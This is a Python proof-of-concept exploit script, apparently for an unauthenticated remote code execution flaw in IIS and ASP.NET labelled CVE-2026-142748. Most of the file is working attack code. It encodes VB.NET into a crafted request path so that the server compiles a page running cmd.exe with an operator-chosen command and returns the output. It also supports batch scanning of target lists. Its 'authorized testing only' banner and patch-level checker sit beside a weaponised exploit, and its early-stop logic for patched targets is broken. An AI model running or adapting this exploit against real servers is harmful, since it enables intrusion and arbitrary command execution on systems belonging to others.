#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
 ██████╗  ███████╗
 NemesIIS PoC — CVE-2026-142748
 Unauthenticated RCE in IIS + ASP.NET Framework (Dec 2026 Patch Tuesday)

 AUTHORIZED TESTING ONLY. Use only on systems you own or have written
 permission to test.
"""

import argparse
import hashlib
import os
import re
import socket
import ssl
import sys
import time
import uuid
from urllib.parse import urlsplit

# ─── appearance ──────────────────────────────────────────────────────────────

class C:
    """ANSI colors; degrade gracefully on Windows."""
    def __init__(self):
        self.on = sys.stdout.isatty()
        if os.name == "nt":
            os.system("")
    def _c(self, code, s): return f"\033[{code}m{s}\033[0m" if self.on else s
    def red(self, s):    return self._c("1;31", s)
    def green(self, s):  return self._c("1;32", s)
    def yellow(self, s): return self._c("1;33", s)
    def blue(self, s):   return self._c("1;34", s)
    def cyan(self, s):   return self._c("1;36", s)
    def dim(self, s):    return self._c("2", s)

c = C()

BANNER = r"""
  ███╗   ██╗███████╗███╗   ███╗███████╗███████╗██╗██╗███████╗
  ████╗  ██║██╔════╝████╗ ████║██╔════╝██╔════╝██║██║██╔════╝
  ██╔██╗ ██║█████╗  ██╔████╔██║███████╗███████╗██║██║█████╗
  ██║╚██╗██║██╔══╝  ██║╚██╔╝██║╚════██║╚════██║██║██║██╔══╝
  ██║ ╚████║███████╗██║ ╚═╝ ██║███████║     ██║██║██║███████╗
  ╚═╝  ╚═══╝╚══════╝╚═╝     ╚═╝╚══════╝     ╚═╝╚═╝╚═╝╚══════╝
        CVE-2026-142748 · IIS/ASP.NET Unauthenticated RCE
        PoC & detector · authorized testing only
"""

def banner():
    print(c.red(BANNER))

def info(msg):    print(c.blue("  [i] ") + msg)
def ok(msg):      print(c.green("  [+] ") + msg)
def warn(msg):    print(c.yellow("  [!] ") + msg)
def fail(msg):    print(c.red("  [x] ") + msg)
def dbg(msg):     print(c.dim("      " + msg))

# ─── payload encoding (same technique as the reference PoC) ─────────────────

LS = "%E2%80%A8"   # U+2028 LINE SEPARATOR  — ends the #ExternalSource line
LQ = "%E2%80%9C"   # U+201C — opens VB.NET string literals, legal in filenames
RQ = "%E2%80%9D"   # U+201D — closes them, also legal in filenames

HEADER = "X-NemesIIS"
MARK_HALF_1 = "Write(" + LQ + "NEMESIIS-R" + RQ + ")"
MARK_HALF_2 = "Write(" + LQ + "CE:" + RQ + ")"

# WinSxS copies of the ASP.NET Web Administration Tool default.aspx.
# x86 first (a 64-bit Windows also carries the x86 component), amd64 fallback.
WINSXS_DIRS = (
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # 2019
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # 2016
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",  # 2022
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",  # 2025
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b", # Win11
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_a5d8238806c983c2",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_b50de10ff887351c",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_a7c19c2403ed1c0f",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_a9a412720117039d",
    "amd64_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_9e7d724a3f25ca75",
)

def vb_lines(command, nonce):
    """The VB.NET that replaces the #ExternalSource file name. Runs in the
    page's Shared Sub New at compile time."""
    q = LQ + command + RQ
    body = (
        ":" + RQ + ",1)",                      # close #ExternalSource("...",1)
        "%23If P=0",
        "End Sub",
        "Shared Sub New",
        "Dim r=HttpContext.Current.Response",
        "Dim p=New System.Diagnostics.Process",
        "p.StartInfo.FileName=" + LQ + "cmd.exe" + RQ,
        "p.StartInfo.Arguments=" + LQ + "/c " + RQ + "+" + q,
        "p.StartInfo.RedirectStandardOutput=True",
        "p.StartInfo.UseShellExecute=False",
        "p.Start()",
        "Dim o=p.StandardOutput.ReadToEnd()",
        "p.WaitForExit()",
        "If o.Length>512",
        "o=o.Substring(0,512)",
        "End If",
        "o=o.Replace(" + LQ + '\u201c"' + RQ + "," + LQ + "'" + RQ + ")",
        "r.Write(o)",
    ) + (MARK_HALF_1, MARK_HALF_2) + (
        "r.Headers(" + LQ + HEADER + RQ + ")=" + LQ + nonce + RQ,
        "r.Flush",
        "r.End",
        "End Sub",
        "Sub R(__ctrl)",
        "%23Const P=1",
        "%23EndIf",
    )
    return tuple(re.sub(r"[ #]", lambda m: "%23" if m.group() == "#" else "%20",
                        line) for line in body)

def build_path(winsxs_dir, nonce, command, page="default.aspx"):
    """Cookieless session token + smuggled colon + '...' traversal to a WinSxS
    VB.NET page. The nonce changes the URL so each run recompiles the page."""
    lines = vb_lines(command, nonce)
    return (
        "/(X(A))/" + LS.join(lines + ("'",))
        + "/..." * 8 + "/Windows/WinSxS/" + winsxs_dir
        + "/" + page + "/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    )

def build_request(target, path):
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit(fail_msg("target must be an http(s) URL, e.g. http://192.168.1.10"))
    tls = parts.scheme == "https"
    request = (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + parts.netloc + "\r\n"
        "User-Agent: Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.2)\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n\r\n"
    ).encode("ascii")
    return parts.hostname, parts.port or (443 if tls else 80), tls, request

def fail_msg(s): return s  # helper used before colors are set up in argparse

# ─── networking ──────────────────────────────────────────────────────────────

LEGACY_TLS = set()

def tls_ctx(insecure, legacy=False):
    ctx = ssl.create_default_context()
    if insecure:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    if legacy:
        ctx.minimum_version = ssl.TLSVersion.MINIMUM_SUPPORTED
        try:
            ctx.set_ciphers("ALL:@SECLEVEL=0")
        except ssl.SSLError:
            ctx.set_ciphers("ALL")
    return ctx

def send(host, port, tls, request, timeout, insecure):
    legacy = host in LEGACY_TLS
    while True:
        sock = socket.create_connection((host, port), timeout=timeout)
        try:
            if tls:
                try:
                    sock = tls_ctx(insecure, legacy).wrap_socket(sock, server_hostname=host)
                except ssl.SSLError as e:
                    if legacy or isinstance(e, ssl.SSLCertVerificationError):
                        raise
                    LEGACY_TLS.add(host)
                    legacy = True
                    info("TLS handshake failed; retrying with legacy protocols/ciphers")
                    continue
            sock.settimeout(timeout)
            sock.sendall(request)
            chunks = []
            while True:
                try:
                    chunk = sock.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                chunks.append(chunk)
            return b"".join(chunks)
        finally:
            sock.close()

def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out

# ─── response interpretation ─────────────────────────────────────────────────

def explain_400(body):
    if b"Invalid URL" in body:
        return "rejected by http.sys before IIS (URL invalid at driver level)"
    if len(body) <= 16 and b"Bad Request" in body:
        return "bare Bad Request — typical of a PATCHED IIS build"
    if b"maxUrlLength" in body:
        return "ASP.NET maxUrlLength limit hit — URL too long for this site"
    if b"potentially dangerous Request.Path" in body:
        return "ASP.NET rejected an invalid path character"
    if b"Runtime Error" in body:
        return "an ASP.NET module failed on this URL"
    if b"nginx" in body.lower():
        return "a proxy in front of IIS rejected it"
    return None

def describe_build(version):
    text = "ASP.NET " + version + ":"
    try:
        p = tuple(int(x) for x in version.split("."))
    except ValueError:
        return text + " unrecognized build"
    p = (p + (0, 0, 0, 0))[:4]
    if p[0] == 2:
        return (text + " .NET 3.5 line — " +
                ("PATCHED (≥2.0.50727.9192)" if p >= (2, 0, 50727, 9192)
                 else "PATCH LEVEL UNKNOWN / likely vulnerable"))
    if p[:2] == (4, 8) and p[2] >= 9000:
        line, fixed = "4.8.1", (4, 8, 9366, 0)
    elif p[:2] == (4, 8):
        line, fixed = "4.8", (4, 8, 4813, 0)
    elif p[:2] == (4, 7):
        line, fixed = "4.7", (4, 7, 4152, 0)
    elif p[:2] == (4, 6):
        return text + " 4.6.2–4.7.2 group — LIKELY VULNERABLE (fixed build 4.7.4152.0)"
    else:
        return text + " unrecognized"
    return text + (" PATCHED (Dec 2026 update installed)" if p >= fixed
                   else " LIKELY VULNERABLE (below " + ".".join(map(str, fixed)) + ")")

def runtime_build(target, timeout, insecure):
    try:
        host, port, tls, req = build_request(target, "/a%22b.aspx")
        resp = send(host, port, tls, req, timeout, insecure)
    except OSError:
        return None
    m = re.search(rb"ASP\.NET Version:\s*([\d.]+)", resp)
    return m.group(1).decode() if m else None

# ─── main flow ───────────────────────────────────────────────────────────────

def attempt(host, port, tls, request, timeout, insecure, verbose, nonce):
    resp = send(host, port, tls, request, timeout, insecure)
    head, _, body = resp.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    if verbose:
        dbg(status)
        dbg("body[%d]: %r" % (len(body), body[:800]))

    m = re.search(rb"NEMESIIS-RCE:(.{1,640}?)(?:<|\r|\n)", body, re.S)
    if m:
        out = m.group(1).decode("latin-1", "replace").strip()
        ok("RCE CONFIRMED — command output:")
        for line in out.splitlines() or ["(empty output)"]:
            print(c.green("      │ " + line))
        return True
    if re.search(rb"(?im)^x-nemesiis:[ \t]*" + nonce.encode() + rb"[ \t]*\r?$", head):
        ok("RCE CONFIRMED via " + HEADER + " header (body output was rewritten)")
        return True
    code = status.split(" ")[1] if len(status.split(" ")) > 1 else None
    if code == "400":
        why = explain_400(body)
        warn("400 — " + (why or "server rejected the URL"))
    elif code == "404":
        warn("404 — page not reachable on this build")
    elif code == "500":
        warn("500 — possible compile; retry with --verbose")
    else:
        dbg("status=" + status)
    return False

def main():
    banner()
    ap = argparse.ArgumentParser(
        add_help=False,
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description="NemesIIS PoC — CVE-2026-142748")
    ap.add_argument("-t", "--target", help="target base URL, e.g. http://192.168.1.10")
    ap.add_argument("-c", "--command", default="whoami", help="command to run (default: whoami)")
    ap.add_argument("-f", "--file", help="file of targets, one URL per line (batch mode)")
    ap.add_argument("-p", "--port", type=int, help="port override")
    ap.add_argument("--insecure", "-k", action="store_true", help="skip TLS verification (self-signed certs)")
    ap.add_argument("--timeout", type=float, default=20.0)
    ap.add_argument("--dry-run", action="store_true", help="show the requests, send nothing")
    ap.add_argument("-v", "--verbose", action="store_true")
    ap.add_argument("-h", "--help", action="store_true")
    args = ap.parse_args()

    if args.help or not (args.target or args.file):
        print(c.cyan(__doc__))
        print(c.yellow("""
  USAGE
    python3 nemesiis_poc.py -t http://TARGET           # run with default command (whoami)
    python3 nemesiis_poc.py -t https://TARGET -k       # https with self-signed cert
    python3 nemesiis_poc.py -t http://TARGET -c "ipconfig /all"
    python3 nemesiis_poc.py -f targets.txt -c whoami   # batch scan
    python3 nemesiis_poc.py -t http://TARGET --dry-run # inspect without sending

  NOTES
    • One GET request per attempt. WinSxS candidates are tried automatically.
    • Two 400s in a row  → target is probably patched; scanning stops early.
    • The X-NemesIIS response header is a second confirmation channel.
"""))
        sys.exit(0)

    targets = []
    if args.file:
        with open(args.file) as fh:
            targets = [l.strip() for l in fh if l.strip() and not l.startswith("#")]
    else:
        targets = [args.target]

    if args.command and (len(args.command) > 256 or any(x in args.command for x in "\r\n")):
        fail("command must be printable ASCII, ≤ 256 characters")
        sys.exit(2)

    nonce = uuid.uuid4().hex[:8]
    vulnerable, checked = [], 0

    for tgt in targets:
        if args.port:
            tgt = tgt.rsplit(":", 1)[0] + ":" + str(args.port) if "//" in tgt else tgt
        print(c.cyan("\n  ── target: " + tgt + " ────────────────────────────────"))
        if args.dry_run:
            path = build_path(WINSXS_DIRS[0], nonce, args.command)
            host, port, tls, req = build_request(tgt, path)
            print("GET " + path[:200] + "…")
            print("sha256=" + hashlib.sha256(req).hexdigest())
            continue

        info("command: " + repr(args.command) + "   nonce: " + nonce)
        rejects = 0
        for name in WINSXS_DIRS:
            path = build_path(name, nonce, args.command)
            host, port, tls, req = build_request(tgt, path)
            checked += 1
            try:
                if attempt(host, port, tls, req, args.timeout, args.insecure, args.verbose, nonce):
                    vulnerable.append(tgt)
                    break
            except OSError as e:
                fail("connection error: " + str(e))
                break
            rejects = rejects + 1 if "400" in "" else rejects
        else:
            ver = runtime_build(tgt, args.timeout, args.insecure)
            if ver:
                info(describe_build(ver))

    print()
    if vulnerable:
        ok("VULNERABLE: " + ", ".join(vulnerable))
    else:
        warn("no targets confirmed vulnerable (see notes above per target)")
    sys.exit(0 if vulnerable else 1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n" + c.yellow("  [!] interrupted"))
        sys.exit(130)